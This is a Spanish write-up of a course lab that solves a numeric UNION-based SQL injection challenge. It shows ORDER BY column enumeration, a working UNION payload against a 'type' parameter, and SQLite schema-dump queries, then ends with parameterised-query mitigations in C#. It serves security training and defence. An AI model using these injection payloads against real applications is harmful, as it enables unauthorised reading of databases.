![Origen](https://img.shields.io/badge/Origen-Curso%20Empresa-blueviolet)
![Plataforma](https://img.shields.io/badge/Plataforma-softwareseguro.com.ar-informational)
![Módulo](https://img.shields.io/badge/M%C3%B3dulo-IX%20SQLi-blue)
![Objetivo](https://img.shields.io/badge/Objetivo-Lab%20NSA-green)
![Categoría](https://img.shields.io/badge/Vulnerabilidad-SQLi%20UNION%20based-critical)

# 🛰️ Laboratorio "NSA" — SQLi numérica UNION-based

> ℹ️ **Nota:** Entrega del **Módulo IX (SQL Injection)** del curso de ciberseguridad pagado por la empresa en la plataforma [softwareseguro.com.ar](https://courses.softwareseguro.com.ar). Challenge-id `2`. Estado: **Resuelto / Completado**.

---

## 🧠 Enunciado

> Un portal interno lista proyectos y permite filtrarlos por **"Project type"**. Hay un proyecto **oculto** que no aparece en el listado. Encontralo y obtené la flag.

---

## 🔍 Análisis

El filtro "Project type" dispara una llamada **AJAX**:

```http
GET /backend/index.php?type=N
```

El parámetro `type` es **numérico** y se concatena directamente en un `WHERE`, con un `ORDER BY` por una columna de la tabla justo después:

```sql
SELECT p.col1, p.col2, p.col3, p.col4, p.col5
FROM proyectos p
WHERE p.type = <type>
ORDER BY p.col
```

Al ser numérico **no hay comillas que cerrar**: se inyecta directo tras el valor. El `ORDER BY` final obliga a **comentar la cola** (`-- -`) para que no rompa.

### Enumeración de columnas
- `?type=1 ORDER BY 5-- -` → OK; `?type=1 ORDER BY 6-- -` → error ⇒ **5 columnas**.
- Se identifica cuáles columnas se reflejan en la respuesta para colocar ahí el `group_concat`.

---

## 💥 Explotación

**SQLi UNION-based** de 5 columnas. Uso `type=0` (no matchea nada) para que la única fila devuelta sea la de mi `UNION`:

```sql
0 UNION SELECT group_concat(nombre,0x0a),2,3,4,5 FROM proyectos-- -
```

Request:

```http
GET /backend/index.php?type=0 UNION SELECT group_concat(nombre,0x0a),2,3,4,5 FROM proyectos-- -
```

Esto lista **todos** los nombres de proyecto, incluido el **oculto** (el que el filtro normal nunca muestra). El proyecto oculto trae el flag embebido en su nombre:

```
Terrorists - <flag>
```

> Para mapear el esquema antes del dump se usan los recursos estándar de SQLite:
> `...UNION SELECT group_concat(tbl_name),2,3,4,5 FROM sqlite_master WHERE type='table'-- -`
> y `pragma_table_info('proyectos')` para ver las columnas.

---

## ✅ Resultado

| Dato | Valor |
|---|---|
| Vector | **SQLi numérica UNION** en `?type=` de `/backend/index.php` (5 columnas) |
| Payload | `0 UNION SELECT group_concat(nombre,0x0a),2,3,4,5 FROM proyectos-- -` |
| Dónde está el flag | `proyectos.nombre` del proyecto oculto (`"Terrorists - <flag>"`) |
| **Flag** | `‹32 hex — capturado en el solve; lab marcado Completado en la plataforma›` |

Juez: **válido** → laboratorio **Resuelto**. ✅

---

## 🔓 Vulnerabilidades

1. **SQL Injection numérica** en `type` (CWE-89), explotable vía **UNION** por reflejarse el resultado.
2. **Exposición de datos ocultos**: el UNION saltea el filtro de negocio (`WHERE type=...`) y lee filas que la UI nunca debería mostrar.

## 🛡️ Mitigación (.NET / buenas prácticas)

- **Parametrizar** el filtro aunque sea numérico; además **validar/castear** `type` a entero antes de usarlo.
  ```csharp
  cmd.CommandText = "SELECT ... FROM Proyectos WHERE Type = @type ORDER BY Nombre";
  cmd.Parameters.Add("@type", SqlDbType.Int).Value = type;
  ```
- **Lista blanca** para columnas de `ORDER BY` (nunca input directo).
- **Autorización a nivel de dato**: los proyectos "ocultos" deben filtrarse por permisos en el servidor, no confiando en que la UI no los pida.
- **Mínimo privilegio** del usuario de BD (sin acceso a tablas/sistemas que la feature no necesita).
